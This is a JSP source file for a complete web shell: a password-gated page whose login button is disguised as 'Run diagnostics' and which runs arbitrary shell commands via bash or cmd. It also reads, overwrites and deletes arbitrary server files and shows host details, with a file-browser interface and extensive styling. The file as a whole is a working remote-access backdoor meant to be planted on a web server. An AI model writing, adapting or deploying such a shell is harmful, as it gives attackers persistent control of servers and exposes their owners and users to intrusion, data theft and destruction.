<%@ page import="java.io.*, java.util.*, java.nio.file.*, java.nio.charset.StandardCharsets" %>
<%@ page import="java.util.concurrent.*, java.net.*, java.security.MessageDigest" %>
<%@ page import="java.net.URLEncoder" %>
<%@ page contentType="text/html; charset=UTF-8" %>
<%@ page pageEncoding="UTF-8" %>
<%
    // Configuration
    final String PASSWORD="complicatedRelationships123!";
    // Change this for security
    final String SESSION_ATTR="webshell_auth";
    final int MAX_HISTORY=100;
    // Authentication check
    boolean isAuthenticated=false;
    if (request.getParameter("logout") !=null) {
        session.removeAttribute(SESSION_ATTR);
        response.sendRedirect(request.getRequestURI());
        return;
    }
    if (session.getAttribute(SESSION_ATTR) !=null) {
        isAuthenticated=true;
    } else if (request.getMethod().equals("POST") && request.getParameter("password")
    !=null) {
        if (PASSWORD.equals(request.getParameter("password"))) {
            session.setAttribute(SESSION_ATTR, true);
            isAuthenticated=true;
        }
    }
    if (!isAuthenticated) {

%>
<!DOCTYPE html>
<html>

    <head>
        <meta charset="UTF-8">
        <meta name="viewport"
        content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
        <title>Web Shell - Login</title>
        <style>
                    * {
                        margin: 0;
                        padding: 0;
                        box-sizing: border-box;
                    }

                    body {
                        font-family: 'Courier New', monospace;
                        background: #1a1a1a;
                        color: #00ff00;
                        height: 100vh;
                        display: flex;
                        align-items: center;
                        justify-content: center;
                    }

                    .login-container {
                        background: #2d2d2d;
                        padding: 2rem;
                        border-radius: 8px;
                        border: 1px solid #00ff00;
                        box-shadow: 0 0 20px rgba(0, 255, 0, 0.3);
                        width: 90%;
                        max-width: 400px;
                    }

                    /* Mobile Responsive Login */
                    @media (max-width: 480px) {
                        .login-container {
                            padding: 1.5rem;
                            margin: 1rem;
                        }

                        h2 {
                            font-size: 1.5em;
                        }

                        input[type="password"] {
                            padding: 1rem;
                            font-size: 16px;
                        }

                        /* Prevent zoom on iOS */
                        button {
                            padding: 1rem;
                            font-size: 16px;
                        }
                    }

                    h2 {
                        margin-bottom: 1.5rem;
                        text-align: center;
                        color: #00ff00;
                    }

                    .form-group {
                        margin-bottom: 1rem;
                    }

                    label {
                        display: block;
                        margin-bottom: 0.5rem;
                        color: #00ff00;
                    }

                    input[type="password"] {
                        width: 100%;
                        padding: 0.75rem;
                        background: #1a1a1a;
                        border: 1px solid #00ff00;
                        color: #00ff00;
                        border-radius: 4px;
                        font-family: inherit;
                    }

                    button {
                        width: 100%;
                        padding: 0.75rem;
                        background: #00ff00;
                        color: #1a1a1a;
                        border: none;
                        border-radius: 4px;
                        cursor: pointer;
                        font-weight: bold;
                        transition: all 0.3s;
                    }

                    button:hover {
                        background: #00cc00;
                        transform: translateY(-2px);
                    }

                    button:focus {
                        outline: 2px solid #00ffff;
                        outline-offset: 2px;
                    }
                </style>
    </head>

    <body>
        <div class="login-container">
            <%-- <h2>Web Shell Access</h2> --%>
            <form method="post">
                <div class="form-group">
                    <label for="password">Password:</label>
                    <input type="password" id="password" name="password" required>
                </div>
                <button type="submit">Run diagnostics</button>
            </form>
        </div>
    </body>

</html>
<%
    return;
    }
    // Command execution and file operations
    String currentDir = request.getParameter("dir");
    if (currentDir == null || currentDir.isEmpty()) {
        currentDir=System.getProperty("user.dir");
    }
    String command = request.getParameter("cmd");
    String output = "";
    String error = "";
    if (command != null && !command.trim().isEmpty()) {
        try {
            String[] cmdParts = command.trim().split("\\s+", 2);
            String mainCommand = cmdParts[0];
            String args = cmdParts.length > 1 ? cmdParts[1] : "";

            switch (mainCommand) {
                case "nano":
                if (args.isEmpty()) {
                    error = "Usage: nano <filename>";
                } else {
                    String filePath = Paths.get(currentDir, args).toString();
                    if (Files.exists(Paths.get(filePath))) {
                        // Return JavaScript to open editor using window.open
                        output = "<script>window.open('', '_blank', 'width=900,height=700').document.write('<script>setTimeout(() => { window.opener.editFile(\\\"' + filePath.replace('\\\\', '\\\\\\\\') + '\\\"); window.close(); }, 100);</scr' + 'ipt>');</script>";
                    } else {
                        error = "File not found: " + args;
                    }
                }
                break;

                case "cat":
                if (args.isEmpty()) {
                    error = "Usage: cat <filename>";
                } else {
                    String filePath = Paths.get(currentDir, args).toString();
                    if (Files.exists(Paths.get(filePath))) {
                        String content = new String(Files.readAllBytes(Paths.get(filePath)), StandardCharsets.UTF_8);
                        output = content;
                    } else {
                        error = "File not found: " + args;
                    }
                }
                break;

                case "cd":
                String newPath = args.trim();
                Path targetPath;

                if (newPath.equals("..")) {
                    targetPath = Paths.get(currentDir).getParent();
                } else if (newPath.startsWith("/")) {
                    targetPath = Paths.get(newPath);
                } else {
                    targetPath = Paths.get(currentDir, newPath);
                }

                if (targetPath != null && Files.exists(targetPath) && Files.isDirectory(targetPath)) {
                    currentDir = targetPath.toAbsolutePath().toString();
                    output = "Changed directory to: " + currentDir;
                } else {
                    error = "Directory not found: " + newPath;
                }
                break;

                default:
                // Execute other commands normally
                ProcessBuilder pb = new ProcessBuilder();
                if (System.getProperty("os.name").toLowerCase().contains("win")) {
                    pb.command("cmd", "/c", command);
                } else {
                    pb.command("bash", "-c", command);
                }
                pb.directory(new File(currentDir));
                pb.redirectErrorStream(true);

                Process process = pb.start();
                StringBuilder sb = new StringBuilder();

                try (BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()))) {
                    String line;
                    while ((line = reader.readLine()) != null) {
                        sb.append(line).append("\n");
                    }
                }

                int exitCode = process.waitFor();
                output = sb.toString();
                if (exitCode != 0) {
                    error = "Command exited with code: " + exitCode;
                }
            }
        } catch (Exception e) {
            error = "Error executing command: " + e.getMessage();
        }
    }

    // File operations
    String fileAction = request.getParameter("fileAction");
    String fileContent = "";
    String filePath = "";

    if (fileAction != null) {
        try {
            switch (fileAction) {
                case "view":
                filePath = request.getParameter("filePath");
                if (filePath != null && Files.exists(Paths.get(filePath))) {
                    fileContent = new String(Files.readAllBytes(Paths.get(filePath)), StandardCharsets.UTF_8);
                    response.setContentType("text/plain; charset=UTF-8");
                    response.setCharacterEncoding("UTF-8");
                    out.print(fileContent);
                    out.flush();
                    return;
                }
                break;
                case "save":
                filePath = request.getParameter("filePath");
                String content = request.getParameter("fileContent");
                if (filePath != null && content != null) {
                    Files.write(Paths.get(filePath), content.getBytes(StandardCharsets.UTF_8));
                    response.sendRedirect(request.getRequestURI() + "?dir=" + URLEncoder.encode(currentDir, "UTF-8"));
                    return;
                }
                break;
                case "delete":
                String deletePath = request.getParameter("filePath");
                if (deletePath != null) {
                    Files.deleteIfExists(Paths.get(deletePath));
                }
                break;
                case "mkdir":
                String mkdirPath = request.getParameter("newDir");
                if (mkdirPath != null) {
                    Files.createDirectories(Paths.get(currentDir, mkdirPath));
                }
                break;
                case "touch":
                String touchPath = request.getParameter("newFile");
                if (touchPath != null) {
                    Files.createFile(Paths.get(currentDir, touchPath));
                }
                break;
            }
        } catch (Exception e) {
            error = "File operation error: " + e.getMessage();
        }
    }

    // Get directory listing
    List<Map<String, Object>> files = new ArrayList<>();
    try {
        Path dirPath = Paths.get(currentDir);
        if (Files.exists(dirPath) && Files.isDirectory(dirPath)) {
            try (DirectoryStream<Path> stream = Files.newDirectoryStream(dirPath)) {
                for (Path path : stream) {
                    Map<String, Object> fileInfo = new HashMap<>();
                    fileInfo.put("name", path.getFileName().toString());
                    fileInfo.put("path", path.toString());
                    fileInfo.put("isDirectory", Files.isDirectory(path));
                    fileInfo.put("size", Files.isDirectory(path) ? 0 : Files.size(path));
                    fileInfo.put("lastModified", Files.getLastModifiedTime(path).toString());
                    files.add(fileInfo);
                }
            }
            // Sort files: directories first, then files, both alphabetically
            files.sort((a, b) -> {
                boolean aIsDir = (Boolean) a.get("isDirectory");
                boolean bIsDir = (Boolean) b.get("isDirectory");
                if (aIsDir != bIsDir) {
                    return aIsDir ? -1 : 1;
                }
                return ((String) a.get("name")).compareToIgnoreCase((String) b.get("name"));
            }
            );
        }
    } catch (Exception e) {
        error = "Error reading directory: " + e.getMessage();
    }

%>
<!DOCTYPE html>
<html>

    <head>
        <meta charset="UTF-8">
        <meta name="viewport"
        content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
        <title>Web Shell</title>
        <style>
                                                    * {
                                                        margin: 0;
                                                        padding: 0;
                                                        box-sizing: border-box;
                                                    }

                                                    body {
                                                        font-family: 'Courier New', monospace;
                                                        background: #1a1a1a;
                                                        color: #00ff00;
                                                    }

                                                    .container {
                                                        max-width: 1400px;
                                                        margin: 0 auto;
                                                        padding: 20px;
                                                    }

                                                    /* Mobile Responsive Design */
                                                    @media (max-width: 768px) {
                                                        .container {
                                                            padding: 10px;
                                                        }

                                                        .header {
                                                            display: flex;
                                                            flex-direction: column;
                                                            gap: 12px;
                                                            padding: 16px;
                                                            margin-bottom: 16px;
                                                            background: linear-gradient(135deg, #2d2d2d 0%, #1a1a1a 100%);
                                                            border-radius: 8px;
                                                            box-shadow: 0 2px 8px rgba(0, 0, 0, 0.15);
                                                            border: 1px solid rgba(0, 255, 0, 0.15);
                                                        }

                                                        .header h1 {
                                                            font-size: 1.4em;
                                                            font-weight: 600;
                                                            margin: 0;
                                                            text-align: center;
                                                            color: #00ff00;
                                                            letter-spacing: 0.5px;
                                                        }

                                                        .header .info {
                                                            display: flex;
                                                            justify-content: space-around;
                                                            align-items: center;
                                                            margin: 0;
                                                        }

                                                        .header .info .btn {
                                                            font-size: 14px;
                                                            padding: 8px 24px;
                                                            border-radius: 6px;
                                                            font-weight: 500;
                                                            transition: all 0.2s ease;
                                                            max-width: 200px;
                                                        }

                                                        .header .info .logout {
                                                            background: linear-gradient(135deg, #dc3545, #c82333);
                                                            color: white;
                                                            border: none;
                                                        }

                                                        .header .info .logout:hover {
                                                            transform: translateY(-1px);
                                                            box-shadow: 0 2px 6px rgba(220, 53, 69, 0.3);
                                                        }

                                                        /* Hide theme and stats buttons on mobile */
                                                        .header .info #themeToggleBtn,
                                                        .header .info button[onclick*="togglePerformance"] {
                                                            display: none !important;
                                                        }

                                                        .system-info {
                                                            font-size: 9px;
                                                            line-height: 1.3;
                                                            text-align: center;
                                                            padding: 6px 8px;
                                                            background: rgba(0, 255, 0, 0.05);
                                                            border-radius: 4px;
                                                            border: 1px solid rgba(0, 255, 0, 0.1);
                                                            margin: 0;
                                                            color: #00ff00;
                                                        }

                                                        /* Hide floating action button on mobile */
                                                        .floating-action-btn {
                                                            display: none !important;
                                                        }

                                                        .main-content {
                                                            display: flex;
                                                            flex-direction: column;
                                                            gap: 15px;
                                                        }

                                                        .panel {
                                                            padding: 10px;
                                                            width: 100%;
                                                        }

                                                        .panel-header {
                                                            padding: 8px;
                                                            margin: -10px -10px 10px -10px;
                                                            font-size: 14px;
                                                        }

                                                        .file-browser {
                                                            height: 300px;
                                                        }

                                                        .terminal {
                                                            height: 300px;
                                                            font-size: 12px;
                                                        }

                                                        .command-line {
                                                            flex-direction: column;
                                                            gap: 10px;
                                                        }

                                                        .prompt {
                                                            margin-right: 0;
                                                            margin-bottom: 5px;
                                                        }

                                                        .form-group input,
                                                        .form-group select {
                                                            padding: 12px;
                                                            font-size: 16px;
                                                        }

                                                        /* Prevent zoom on iOS */
                                                        .btn {
                                                            padding: 12px 20px;
                                                            font-size: 16px;
                                                            margin-bottom: 10px;
                                                        }

                                                        .file-item {
                                                            padding: 12px;
                                                            min-height: 44px;
                                                        }

                                                        /* Minimum touch target */
                                                        .system-info {
                                                            font-size: 11px;
                                                        }
                                                    }

                                                    @media (max-width: 480px) {
                                                        .container {
                                                            padding: 5px;
                                                        }

                                                        .header h1 {
                                                            font-size: 1.2em;
                                                        }

                                                        .file-browser {
                                                            height: 250px;
                                                        }

                                                        .terminal {
                                                            height: 250px;
                                                            font-size: 11px;
                                                        }

                                                        .file-info {
                                                            font-size: 10px;
                                                        }
                                                    }

                                                    .header {
                                                        background: #2d2d2d;
                                                        padding: 15px;
                                                        border-radius: 8px;
                                                        margin-bottom: 20px;
                                                        border: 1px solid #00ff00;
                                                    }

                                                    .header h1 {
                                                        display: inline-block;
                                                        margin-right: 20px;
                                                    }

                                                    .header .info {
                                                        float: right;
                                                        font-size: 14px;
                                                    }

                                                    .main-content {
                                                        display: block;
                                                        width: 100%;
                                                    }

                                                    /* Tab Navigation Styles */
                                                    .tab-container {
                                                        margin-bottom: 15px;
                                                    }

                                                    .tab-buttons {
                                                        display: flex;
                                                        background: #333;
                                                        border-radius: 8px 8px 0 0;
                                                    }

                                                    .tab-button {
                                                        flex: 1;
                                                        padding: 12px;
                                                        background: transparent;
                                                        border: none;
                                                        color: #00ff00;
                                                        cursor: pointer;
                                                        transition: all 0.3s;
                                                        font-family: inherit;
                                                        font-size: 14px;
                                                    }

                                                    .tab-button:hover {
                                                        background: #444;
                                                    }

                                                    .tab-button.active {
                                                        background: #2d2d2d;
                                                        border-bottom: 2px solid #00ff00;
                                                    }

                                                    .tab-content {
                                                        display: none;
                                                        width: 100%;
                                                    }

                                                    .tab-content.active {
                                                        display: block;
                                                        width: 100%;
                                                    }

                                                    /* Focus Styles for Tab Navigation */
                                                    .file-item:focus,
                                                    .btn:focus,
                                                    .command-input:focus,
                                                    .tab-button:focus {
                                                        outline: 2px solid #00ffff;
                                                        outline-offset: 2px;
                                                    }

                                                    .file-item.focused {
                                                        background: #003333;
                                                        border-left: 4px solid #00ffff;
                                                    }

                                                    /* Mobile Tab Navigation */
                                                    @media (max-width: 768px) {
                                                        .tab-buttons {
                                                            flex-direction: column;
                                                        }

                                                        .tab-button {
                                                            padding: 15px;
                                                            font-size: 16px;
                                                        }
                                                    }

                                                    /* Enhanced Mobile Layout */
                                                    @media (max-width: 768px) {
                                                        .main-content {
                                                            padding-bottom: 100px;
                                                            /* Space for bottom nav */
                                                        }

                                                        .tab-container {
                                                            display: none;
                                                            /* Hide desktop tabs on mobile */
                                                        }

                                                        .panel {
                                                            width: 100%;
                                                            margin: 0 0 10px 0;
                                                            padding: 10px;
                                                            border-radius: 8px;
                                                        }

                                                        .file-browser {
                                                            height: auto;
                                                            max-height: 300px;
                                                            min-height: 200px;
                                                        }

                                                        .terminal {
                                                            height: auto;
                                                            max-height: 300px;
                                                            min-height: 200px;
                                                        }

                                                        .mobile-bottom-nav {
                                                            position: fixed;
                                                            bottom: 0;
                                                            left: 0;
                                                            right: 0;
                                                            background: #2d2d2d;
                                                            border-top: 1px solid #00ff00;
                                                            display: flex;
                                                            justify-content: space-around;
                                                            padding: 10px 0;
                                                            z-index: 1000;
                                                        }

                                                        .mobile-nav-btn {
                                                            background: transparent;
                                                            border: none;
                                                            color: #00ff00;
                                                            padding: 15px;
                                                            font-size: 20px;
                                                            min-width: 60px;
                                                            min-height: 60px;
                                                            cursor: pointer;
                                                            transition: all 0.2s;
                                                            display: flex;
                                                            flex-direction: column;
                                                            align-items: center;
                                                            justify-content: center;
                                                        }

                                                        .mobile-nav-btn:hover {
                                                            background: #333;
                                                            transform: scale(1.1);
                                                        }

                                                        .mobile-nav-btn.active {
                                                            background: #00ff00;
                                                            color: #1a1a1a;
                                                            border-radius: 8px;
                                                        }

                                                        .floating-action-btn {
                                                            position: fixed;
                                                            bottom: 80px;
                                                            right: 20px;
                                                            width: 56px;
                                                            height: 56px;
                                                            background: #00ff00;
                                                            border-radius: 50%;
                                                            border: none;
                                                            color: #1a1a1a;
                                                            font-size: 24px;
                                                            cursor: pointer;
                                                            box-shadow: 0 4px 12px rgba(0, 255, 0, 0.4);
                                                            z-index: 999;
                                                            transition: all 0.3s;
                                                        }

                                                        .floating-action-btn:hover {
                                                            transform: scale(1.1);
                                                            box-shadow: 0 6px 16px rgba(0, 255, 0, 0.6);
                                                        }
                                                    }

                                                    /* Light Theme Mobile Header */
                                                    @media (max-width: 768px) {
                                                        body.light-theme .header {
                                                            background: linear-gradient(135deg, #ffffff 0%, #f8f9fa 100%);
                                                            border-color: rgba(0, 123, 255, 0.2);
                                                            box-shadow: 0 2px 8px rgba(0, 123, 255, 0.15);
                                                        }

                                                        body.light-theme .header h1 {
                                                            color: #007bff;
                                                        }

                                                        body.light-theme .header .info .logout {
                                                            background: linear-gradient(135deg, #dc3545, #c82333);
                                                            color: white;
                                                            border-color: #dc3545;
                                                        }

                                                        body.light-theme .header .info .logout:hover {
                                                            box-shadow: 0 2px 6px rgba(220, 53, 69, 0.3);
                                                        }

                                                        body.light-theme .system-info {
                                                            background: rgba(0, 123, 255, 0.05);
                                                            border-color: rgba(0, 123, 255, 0.1);
                                                            color: #007bff;
                                                        }
                                                    }

                                                    /* Mobile Terminal Container */
                                                    @media (max-width: 768px) {
                                                        .terminal {
                                                            height: auto !important;
                                                            min-height: 200px;
                                                            max-height: calc(100vh - 120px);
                                                            /* Account for mobile nav */
                                                        }
                                                    }

                                                    .panel-header {
                                                        background: #333;
                                                        padding: 10px;
                                                        border-radius: 8px 8px 0 0;
                                                        font-weight: bold;
                                                    }

                                                    .panel {
                                                        background: #1a1a1a;
                                                        border: 1px solid #00ff00;
                                                        border-radius: 8px;
                                                        padding: 15px;
                                                        margin-bottom: 15px;
                                                        width: 100%;
                                                        box-shadow: 0 4px 12px rgba(0, 0, 0, 0.3);
                                                    }

                                                    .file-browser {
                                                        height: 400px;
                                                        overflow-y: auto;
                                                    }

                                                    .file-item {
                                                        padding: 8px;
                                                        cursor: pointer;
                                                        border-bottom: 1px solid #333;
                                                        display: flex;
                                                        justify-content: space-between;
                                                        position: relative;
                                                    }

                                                    .file-item:hover {
                                                        background: #333;
                                                    }

                                                    .file-item.directory {
                                                        font-weight: bold;
                                                        color: #00ffff;
                                                    }

                                                    .file-item.file {
                                                        color: #00ff00;
                                                    }

                                                    .file-item.selected {
                                                        background: #003333;
                                                        border-left: 4px solid #00ffff;
                                                    }

                                                    .file-info {
                                                        font-size: 12px;
                                                        color: #888;
                                                    }

                                                    .terminal {
                                                        height: 400px;
                                                        overflow-y: auto;
                                                        background: #000;
                                                        padding: 10px;
                                                        border-radius: 4px;
                                                        font-size: 14px;
                                                        line-height: 1.4;
                                                    }

                                                    .command-line {
                                                        display: flex;
                                                        margin-top: 10px;
                                                    }

                                                    .prompt {
                                                        color: #00ff00;
                                                        margin-right: 10px;
                                                    }

                                                    .command-input {
                                                        flex: 1;
                                                        background: transparent;
                                                        border: none;
                                                        color: #00ff00;
                                                        outline: none;
                                                        font-family: inherit;
                                                    }

                                                    .output-line {
                                                        margin: 2px 0;
                                                    }

                                                    .error {
                                                        color: #ff4444;
                                                    }

                                                    .success {
                                                        color: #44ff44;
                                                    }

                                                    .form-group {
                                                        margin-bottom: 15px;
                                                    }

                                                    .form-group label {
                                                        display: block;
                                                        margin-bottom: 5px;
                                                    }

                                                    /* File Browser Input Styling */
                                                    .file-browser-input {
                                                        background: linear-gradient(135deg, #1a1a1a, #2d2d2d);
                                                        border: 1px solid rgba(0, 255, 0, 0.3);
                                                        border-radius: 8px;
                                                        padding: 12px 16px;
                                                        color: #00ff00;
                                                        font-family: 'Courier New', monospace;
                                                        font-size: 14px;
                                                        transition: all 0.3s ease;
                                                        box-shadow: inset 0 2px 4px rgba(0, 0, 0, 0.3);
                                                        width: 150px;
                                                    }

                                                    .file-browser-input:focus {
                                                        outline: none;
                                                        border-color: #00ff00;
                                                        box-shadow: 0 0 0 2px rgba(0, 255, 0, 0.2), inset 0 2px 4px rgba(0, 0, 0, 0.3);
                                                    }

                                                    .file-browser-btn {
                                                        background: linear-gradient(135deg, #00ff00, #00cc00);
                                                        border: none;
                                                        border-radius: 8px;
                                                        padding: 12px 20px;
                                                        color: #1a1a1a;
                                                        font-weight: 600;
                                                        cursor: pointer;
                                                        transition: all 0.3s ease;
                                                        box-shadow: 0 4px 12px rgba(0, 255, 0, 0.3);
                                                        font-family: 'Courier New', monospace;
                                                        font-size: 14px;
                                                    }

                                                    .file-browser-btn:hover {
                                                        transform: translateY(-2px);
                                                        box-shadow: 0 6px 16px rgba(0, 255, 0, 0.4);
                                                        background: linear-gradient(135deg, #00ff00, #00dd00);
                                                    }

                                                    /* Mobile File Browser Inputs */
                                                    @media (max-width: 768px) {
                                                        .file-browser-input {
                                                            width: 100%;
                                                            margin-bottom: 10px;
                                                            font-size: 16px;
                                                            padding: 16px;
                                                            min-height: 44px;
                                                        }

                                                        .file-browser-btn {
                                                            padding: 16px;
                                                            font-size: 16px;
                                                            min-height: 44px;
                                                            margin-bottom: 10px;
                                                        }
                                                    }

                                                    /* Light Theme File Browser Inputs */
                                                    body.light-theme .file-browser-input {
                                                        background: linear-gradient(135deg, #ffffff, #f8f9fa);
                                                        border: 1px solid rgba(0, 123, 255, 0.3);
                                                        color: #007bff;
                                                        box-shadow: inset 0 2px 4px rgba(0, 0, 0, 0.1);
                                                    }

                                                    body.light-theme .file-browser-input:focus {
                                                        border-color: #007bff;
                                                        box-shadow: 0 0 0 2px rgba(0, 123, 255, 0.2), inset 0 2px 4px rgba(0, 0, 0, 0.1);
                                                    }

                                                    body.light-theme .file-browser-btn {
                                                        background: linear-gradient(135deg, #007bff, #0056b3);
                                                        color: white;
                                                        box-shadow: 0 4px 12px rgba(0, 123, 255, 0.3);
                                                    }

                                                    body.light-theme .file-browser-btn:hover {
                                                        box-shadow: 0 6px 16px rgba(0, 123, 255, 0.4);
                                                        background: linear-gradient(135deg, #007bff, #0066cc);
                                                    }

                                                    .btn {
                                                        background: #00ff00;
                                                        color: #1a1a1a;
                                                        border: none;
                                                        padding: 8px 16px;
                                                        border-radius: 4px;
                                                        cursor: pointer;
                                                        margin-right: 10px;
                                                    }

                                                    .btn:hover {
                                                        background: #00cc00;
                                                    }

                                                    .logout {
                                                        float: right;
                                                    }

                                                    .system-info {
                                                        font-size: 12px;
                                                        margin-top: 10px;
                                                    }

                                                    .breadcrumb {
                                                        margin-bottom: 10px;
                                                        font-size: 14px;
                                                    }

                                                    .breadcrumb a {
                                                        color: #00ffff;
                                                        text-decoration: none;
                                                    }

                                                    .breadcrumb a:hover {
                                                        text-decoration: underline;
                                                    }

                                                    /* Light Theme */
                                                    body.light-theme {
                                                        background: #f5f5f5;
                                                        color: #333;
                                                    }

                                                    body.light-theme .container {
                                                        background: #ffffff;
                                                    }

                                                    body.light-theme .header {
                                                        background: #ffffff;
                                                        border: 1px solid #ddd;
                                                    }

                                                    body.light-theme .panel {
                                                        background: #ffffff;
                                                        border: 1px solid #ddd;
                                                    }

                                                    body.light-theme .panel-header {
                                                        background: #f8f9fa;
                                                    }

                                                    body.light-theme .terminal {
                                                        background: #f8f9fa;
                                                        color: #333;
                                                    }

                                                    body.light-theme .command-input {
                                                        color: #333;
                                                    }

                                                    body.light-theme .prompt {
                                                        color: #007bff;
                                                    }

                                                    body.light-theme .btn {
                                                        background: #007bff;
                                                        color: white;
                                                    }

                                                    body.light-theme .btn:hover {
                                                        background: #0056b3;
                                                    }

                                                    body.light-theme .file-item {
                                                        border-bottom: 1px solid #eee;
                                                    }

                                                    body.light-theme .file-item:hover {
                                                        background: #f8f9fa;
                                                    }

                                                    body.light-theme .file-item.directory {
                                                        color: #007bff;
                                                    }

                                                    body.light-theme .file-item.file {
                                                        color: #333;
                                                    }

                                                    body.light-theme .file-item.focused {
                                                        background: #e3f2fd;
                                                        border-left: 4px solid #007bff;
                                                    }

                                                    body.light-theme .file-item.selected {
                                                        background: #e3f2fd;
                                                        border-left: 4px solid #007bff;
                                                    }

                                                    body.light-theme .file-item:focus {
                                                        outline: 2px solid #007bff;
                                                    }

                                                    body.light-theme .form-group input {
                                                        background: #ffffff;
                                                        border: 1px solid #ddd;
                                                        color: #333;
                                                    }

                                                    body.light-theme .tab-button {
                                                        color: #333;
                                                    }

                                                    body.light-theme .tab-button.active {
                                                        background: #ffffff;
                                                        border-bottom: 2px solid #007bff;
                                                    }

                                                    /* Enhanced Animations */
                                                    .file-item {
                                                        transition: all 0.2s ease;
                                                    }

                                                    .btn {
                                                        transition: all 0.2s ease;
                                                    }

                                                    .tab-button {
                                                        transition: all 0.2s ease;
                                                    }

                                                    /* Loading Spinner */
                                                    .spinner {
                                                        border: 2px solid #f3f3f3;
                                                        border-top: 2px solid #00ff00;
                                                        border-radius: 50%;
                                                        width: 20px;
                                                        height: 20px;
                                                        animation: spin 1s linear infinite;
                                                    }

                                                    @keyframes spin {
                                                        0% {
                                                            transform: rotate(0deg);
                                                        }

                                                        100% {
                                                            transform: rotate(360deg);
                                                        }
                                                    }

                                                    /* Terminal Entry Styles */
                                                    .terminal-entry {
                                                        margin-bottom: 8px;
                                                        padding-bottom: 8px;
                                                        border-bottom: 1px solid rgba(0, 255, 0, 0.1);
                                                    }

                                                    .terminal-time {
                                                        font-size: 10px;
                                                        color: #888;
                                                        margin-bottom: 4px;
                                                    }

                                                    .terminal-command {
                                                        font-family: 'Courier New', monospace;
                                                        margin-bottom: 4px;
                                                    }

                                                    .terminal-buffer {
                                                        max-height: 500px;
                                                        overflow-y: auto;
                                                        padding: 10px;
                                                        background: #000;
                                                        border-radius: 4px;
                                                    }

                                                    .terminal::-webkit-scrollbar {
                                                        width: 8px;
                                                    }

                                                    .terminal::-webkit-scrollbar-track {
                                                        background: #1a1a1a;
                                                    }

                                                    .terminal::-webkit-scrollbar-thumb {
                                                        background: #00ff00;
                                                        border-radius: 4px;
                                                    }

                                                    /* Notification Toast */
                                                    .toast {
                                                        position: fixed;
                                                        bottom: 20px;
                                                        right: 20px;
                                                        background: #2d2d2d;
                                                        color: #00ff00;
                                                        padding: 15px;
                                                        border-radius: 8px;
                                                        border: 1px solid #00ff00;
                                                        z-index: 1000;
                                                        display: none;
                                                    }

                                                    .toast.error {
                                                        background: #ff4444;
                                                        color: white;
                                                        border-color: #ff4444;
                                                    }

                                                    .toast.success {
                                                        background: #44ff44;
                                                        color: #1a1a1a;
                                                        border-color: #44ff44;
                                                    }
                                                </style>
    </head>

    <body>
        <div class="container">
            <div class="header">
                <h1>Web Shell</h1>
                <div class="info">
                    <span id="currentTime"></span>
                    <button class="btn" id="themeToggleBtn"
                    onclick="toggleTheme()" tabindex="1000"
                    style="margin-right: 10px;"
                    title="Toggle Theme">Theme</button>
                    <button class="btn" onclick="togglePerformance()"
                    tabindex="1001" style="margin-right: 10px;"
                    title="Performance Monitor">Stats</button>
                    <a href="?logout=1" class="btn logout">Logout</a>
                </div>
                <div class="system-info">
                    <strong>System:</strong>
                    <%= System.getProperty("os.name") %> |
                    <strong>Java:</strong>
                    <%= System.getProperty("java.version") %> |
                    <strong>User:</strong>
                    <%= System.getProperty("user.name") %>
                </div>
                <!-- Performance Monitor -->
                <div id="performanceMonitor"
                style="display: none; margin-top: 10px; font-size: 11px; color: #888;">
                <div>CPU Usage: <span id="cpuUsage">--</span>%</div>
                <div>Memory: <span id="memoryUsage">--</span>MB / <span
                id="totalMemory">--</span>MB</div>
                <div>Active Sessions: <span id="activeSessions">1</span>
            </div>
            <div>Commands Executed: <span id="commandCount">0</span>
        </div>
    </div>
</div>

<div class="main-content">
    <!-- Tab Navigation for Mobile -->
    <div class="tab-container">
        <div class="tab-buttons">
            <button class="tab-button active"
            onclick="switchTab('files', event)"
            tabindex="1">Files</button>
            <button class="tab-button"
            onclick="switchTab('terminal', event)"
            tabindex="2">Terminal</button>
        </div>
    </div>

    <!-- File Browser Panel -->
    <div id="files-tab" class="tab-content active">
        <div class="panel">
            <div class="panel-header">File Browser</div>

            <!-- Search Bar -->
            <div class="search-container"
            style="margin-bottom: 10px;">
            <input type="text" id="fileSearch"
            placeholder="Search files and directories..."
            style="width: 100%; padding: 8px; background: #1a1a1a; border: 1px solid #00ff00; color: #00ff00; border-radius: 4px; font-family: inherit;"
            tabindex="50" onkeyup="filterFiles()">
        </div>

        <!-- Batch Operations -->
        <div class="batch-operations"
        style="margin-bottom: 10px; display: none;"
        id="batchOps">
        <button class="btn" onclick="selectAllFiles()"
        tabindex="51">Select All</button>
        <button class="btn" onclick="deselectAllFiles()"
        tabindex="52">Deselect All</button>
        <button class="btn" onclick="deleteSelectedFiles()"
        tabindex="53"
        style="background: #ff4444;">Delete
        Selected</button>
        <span id="selectedCount"
        style="margin-left: 10px; color: #00ff00;"></span>
    </div>

    <div class="breadcrumb">
        <a href="?dir=<%= URLEncoder.encode(new File(currentDir).getParent() != null ? new File(currentDir).getParent() : "", "UTF-8") %>"
        tabindex="3">../</a> / <%= new File(currentDir).getName() %>
    </div>

    <div class="file-browser" role="list"
    aria-label="Files and directories">
    <%
    for (Map<String, Object> file : files) {

%>
    <div class="file-item <%= (Boolean) file.get("isDirectory") ? "directory" : "file" %>"
    onclick="<%= (Boolean) file.get("isDirectory") ? "window.location.href='?dir=" + file.get("path") + "'" : "toggleFileSelection(this, '" + file.get("path") + "')'" %>"
    tabindex="<%= 4 + files.indexOf(file) %>" role="listitem"
    aria-label="<%= file.get("name") + ((Boolean) file.get("isDirectory") ? " (directory)" : " (file)" ) %>"
    data-filename="<%= file.get("name") %>"
    data-path="<%= file.get("path") %>">
    <div
    style="display: flex; align-items: center;">
    <input
    type="checkbox"
    class="file-checkbox"
    onclick="event.stopPropagation();"
    data-path="<%= file.get("path") %>" data-name="<%= file.get("name") %>" data-isdir="<%= file.get("isDirectory") %>"
    style="margin-right: 10px;">
    <!-- <span><%= (Boolean) file.get("isDirectory") ? "📁" : "📄" %></span> -->
    <span
    style="margin-left: 5px;">
    <%= file.get("name") %>
</span>
</div>
<div class="file-info">
    <%
    if (!(Boolean) file.get("isDirectory")) {

%>
    <%= file.get("size") %> bytes
    <% } %>
</div>
</div>
<% } %>
</div>
</div>

<div style="margin-top: 15px;">
    <form method="post" style="display: flex;">
        <input type="hidden" name="dir"
        value="<%= URLEncoder.encode(currentDir, "UTF-8") %>">
        <input type="hidden" name="fileAction"
        value="mkdir">
        <input type="text" name="newDir"
        placeholder="New directory name"
